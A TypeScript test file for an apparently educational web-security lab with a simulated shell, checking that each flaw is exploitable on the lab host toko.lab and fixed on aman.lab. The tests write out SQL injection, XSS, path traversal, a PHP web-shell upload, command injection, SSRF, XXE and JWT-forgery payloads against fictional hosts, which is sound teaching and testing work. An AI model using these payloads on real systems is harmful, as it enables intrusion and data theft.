import { createShell, run, type Shell } from "@/lib/terminal/shell";
import { failing } from "@/lib/terminal/steps";

let shell: Shell;
beforeEach(() => {
  shell = createShell({});
});
const sh = (command: string) => {
  const r = run(shell, command);
  shell = r.shell;
  return r.lines.map((l) => l.text).join("\n");
};
const login = (host = "toko.lab", user = "budi", password = "budi123") => sh(`curl -s -c sesi.txt -d "user=${user}&password=${password}" http://${host}/login`);

test("pipes pass text along like a real shell", () => {
  expect(sh("echo halo | base64")).toBe("aGFsbwo=");
  expect(sh("echo -n halo | base64")).toBe("aGFsbw==");
  expect(sh("echo aGFsbw== | base64 -d")).toBe("halo");
  sh('echo "satu 200" > log.txt');
  sh('echo "dua 403" >> log.txt');
  sh('echo "tiga 200" >> log.txt');
  expect(sh("grep 200 log.txt")).toBe("satu 200\ntiga 200");
  expect(sh("cat log.txt | grep 200 | wc -l").trim()).toBe("2");
  expect(sh("grep -c 200 log.txt")).toBe("2");
  expect(sh("grep -n DUA log.txt")).toBe("");
  expect(sh("grep -in DUA log.txt")).toBe("2:dua 403");
  expect(sh("tail -n 1 log.txt")).toBe("tiga 200");
  expect(run(shell, "cat |").ok).toBe(false);
});
test("diff shows only what changed", () => {
  sh("echo a > 1.txt");
  sh("echo b > 2.txt");
  expect(sh("diff 1.txt 2.txt")).toBe("1c1\n< a\n---\n> b");
  expect(sh("diff 1.txt 1.txt")).toBe("");
});
test("curl prints the body, the headers, or the whole exchange", () => {
  expect(sh("curl http://toko.lab/")).toContain("Toko Kita");
  expect(sh("curl -i http://toko.lab/produk/1")).toMatch(/^HTTP\/1\.1 200 OK\n[\s\S]*\n\n[\s\S]*Nastar/);
  expect(sh("curl -I http://toko.lab/")).not.toContain("<h1>");
  expect(sh("curl -v http://toko.lab/")).toMatch(/> GET \/ HTTP\/1\.1[\s\S]*< HTTP\/1\.1 200 OK/);
  expect(sh("curl -i http://toko.lab/tidak-ada")).toContain("404 Not Found");
  expect(sh('curl -s -o /dev/null -w "%{http_code}" http://toko.lab/akun')).toBe("401");
  expect(sh('curl -s "http://toko.lab/produk/[1-3]"')).toContain("Kastengel");
});
test("curl explains what went wrong", () => {
  expect(sh("curl http://google.com")).toMatch(/\(6\) Could not resolve host: google\.com[\s\S]*toko\.lab/);
  expect(sh("curl http://toko.lab:8080/")).toContain("(7) Failed to connect");
  expect(sh("curl https://kedaluwarsa.lab/")).toContain("(60) SSL certificate problem: certificate has expired");
  expect(sh("curl")).toContain("(2) no URL specified");
  expect(sh('curl "http://toko.lab/cari?q=kue enak"')).toContain("(3) URL rejected");
  expect(sh("curl http://toko.lab/cari?q=a&b=1")).toContain("parse error");
});
test("network tools know the lab hosts only", () => {
  expect(sh("dig +short toko.lab")).toBe("10.10.0.5");
  expect(sh("dig www.toko.lab CNAME +short")).toBe("toko.lab.");
  expect(sh("dig tidakada.lab")).toContain("NXDOMAIN");
  expect(sh("ping -c 2 toko.lab")).toContain("2 packets transmitted, 2 packets received");
  expect(sh("ping -c 2 kedaluwarsa.lab")).toContain("100.0% packet loss");
  expect(sh("nmap toko.lab")).toMatch(/80\/tcp +open +http[\s\S]*443\/tcp +open/);
  expect(sh("nmap google.com")).toContain("Failed to resolve");
  expect(sh("nc -vz toko.lab 443")).toContain("succeeded");
  expect(sh("ifconfig")).toContain("127.0.0.1");
});
test("cookies keep a login between requests", () => {
  expect(sh("curl -i http://toko.lab/akun")).toContain("401 Unauthorized");
  expect(login()).toContain("Halo, budi");
  expect(sh("curl -b sesi.txt http://toko.lab/akun")).toContain("budi@toko.lab");
  expect(sh('curl -b "sesi=ngawur" http://toko.lab/akun')).toContain("401");
});

// Every weakness exists on toko.lab and is gone on aman.lab, while normal use works on both.
describe.each(["toko.lab", "aman.lab"])("%s", (host) => {
  const weak = host === "toko.lab";
  const url = "http://" + host;
  const has = (text: string, part: string) => expect(text.includes(part)).toBe(weak);
  beforeEach(() => void login(host));

  test("normal use", () => {
    expect(sh(`curl -b sesi.txt ${url}/pesanan/1001`)).toContain("Jl. Melati 5");
    expect(sh(`curl -b sesi.txt ${url}/admin`)).toContain("403");
    expect(sh(`curl "${url}/cari?q=nastar"`)).toContain("Nastar");
    expect(sh(`curl "${url}/unduh?file=katalog.txt"`)).toContain("Nastar");
    expect(sh(`curl -d "user=budi&password=salah" ${url}/login`)).toContain("401");
    sh("echo foto > kue.jpg");
    expect(sh(`curl -b sesi.txt -F "file=@kue.jpg" ${url}/unggah`)).toContain("kue.jpg");
    expect(sh(`curl -b sesi.txt -d "id=1&jumlah=2" ${url}/checkout`)).toContain("90000");
  });
  test("another customer's order", () => has(sh(`curl -b sesi.txt ${url}/pesanan/1002`), "Jl. Kenanga 8"));
  test("SQL injection", () => {
    has(sh(`curl -i --data-urlencode "user=admin'-- " -d "password=x" ${url}/login`), "Halo, admin");
    has(sh(`curl -i --data-urlencode "user=budi'" -d "password=x" ${url}/login`), "500 Internal Server Error");
    has(sh(`curl -G ${url}/produk --data-urlencode "id=1 OR 1=1"`), "Paket Rahasia");
  });
  test("XSS", () => {
    has(sh(`curl -G ${url}/cari --data-urlencode "q=<script>alert(1)</script>"`), "<script>alert(1)</script>");
    sh(`curl -b sesi.txt --data-urlencode "isi=<b>enak</b>" ${url}/komentar`);
    has(sh(`curl ${url}/komentar`), "<b>enak</b>");
  });
  test("CSRF and CORS", () => {
    has(sh(`curl -b sesi.txt -H "Origin: http://jahat.lab" -d "email=x@jahat.lab" ${url}/akun/email`), "Email diubah");
    has(sh(`curl -i -b sesi.txt -H "Origin: http://jahat.lab" ${url}/api/saya`), "Access-Control-Allow-Origin: http://jahat.lab");
  });
  test("sessions and guessing", () => {
    sh(`curl -b sesi.txt -X POST ${url}/logout`);
    has(sh(`curl -b sesi.txt ${url}/akun`), "budi@toko.lab");
    has(sh(`curl -d "user=joko&password=x" ${url}/login`), "User tidak ditemukan");
    for (let i = 0; i < 5; i++) sh(`curl -d "user=siti&password=x" ${url}/login`);
    expect(sh(`curl -i -d "user=siti&password=x" ${url}/login`).includes("429")).toBe(!weak);
  });
  test("path traversal, upload and command injection", () => {
    has(sh(`curl "${url}/unduh?file=../rahasia/config.txt"`), "DB_PASSWORD");
    sh('echo "<?php system(\'id\'); ?>" > foto.php');
    sh(`curl -b sesi.txt -F "file=@foto.php" ${url}/unggah`);
    has(sh(`curl ${url}/unggahan/foto.php`), "uid=33(www-data)");
    has(sh(`curl -G ${url}/cek-server --data-urlencode "host=toko.lab; id"`), "uid=33(www-data)");
    expect(sh(`curl -G ${url}/cek-server --data-urlencode "host=toko.lab"`)).toContain("bytes from");
  });
  test("SSRF and XXE", () => {
    has(sh(`curl -G ${url}/pratinjau --data-urlencode "url=http://127.0.0.1:9000/"`), "Panel internal");
    expect(sh(`curl -G ${url}/pratinjau --data-urlencode "url=http://${host}/produk/1"`)).toContain("Nastar");
    sh(`echo '<!DOCTYPE p [<!ENTITY x SYSTEM "file:///rahasia/config.txt">]>' > p.xml`);
    sh("echo '<pesanan><catatan>&x;</catatan></pesanan>' >> p.xml");
    has(sh(`curl -d @p.xml ${url}/impor`), "DB_PASSWORD");
  });
  test("tokens and API", () => {
    const token = /"token":"([^"]+)"/.exec(sh(`curl -d "user=budi&password=budi123" ${url}/api/token`))![1]!;
    expect(sh(`curl -H "Authorization: Bearer ${token}" ${url}/api/saya`)).toContain('"peran":"pelanggan"');
    const [head, , sign] = token.split(".");
    const forged = `${head}.${btoa('{"user":"budi","peran":"admin"}')}.${sign}`;
    has(sh(`curl -H "Authorization: Bearer ${forged}" ${url}/api/laporan`), "Omzet");
    has(sh(`curl -b sesi.txt ${url}/api/pengguna/3`), "siti@toko.lab");
    has(sh(`curl -X PATCH -b sesi.txt -H "Content-Type: application/json" -d '{"peran":"admin"}' ${url}/api/saya`), '"peran":"admin"');
  });
  test("business rules", () => {
    has(sh(`curl -b sesi.txt -d "id=1&jumlah=1&harga=1" ${url}/checkout`), '"total":1,');
    has(sh(`curl -b sesi.txt -d "id=1&jumlah=-1" ${url}/checkout`), "-45000");
    sh(`curl -b sesi.txt -d "kode=HEMAT10" ${url}/kupon`);
    has(sh(`curl -b sesi.txt -d "kode=HEMAT10" ${url}/kupon`), '"potongan":20');
  });
});
test("a step can ask for a result the learner must have seen", () => {
  expect(failing([{ saw: "403 Forbidden" }], shell, [], "HTTP/1.1 403 Forbidden")).toHaveLength(0);
  expect(failing([{ saw: "403 Forbidden" }], shell, ["curl"], "")).toHaveLength(1);
});
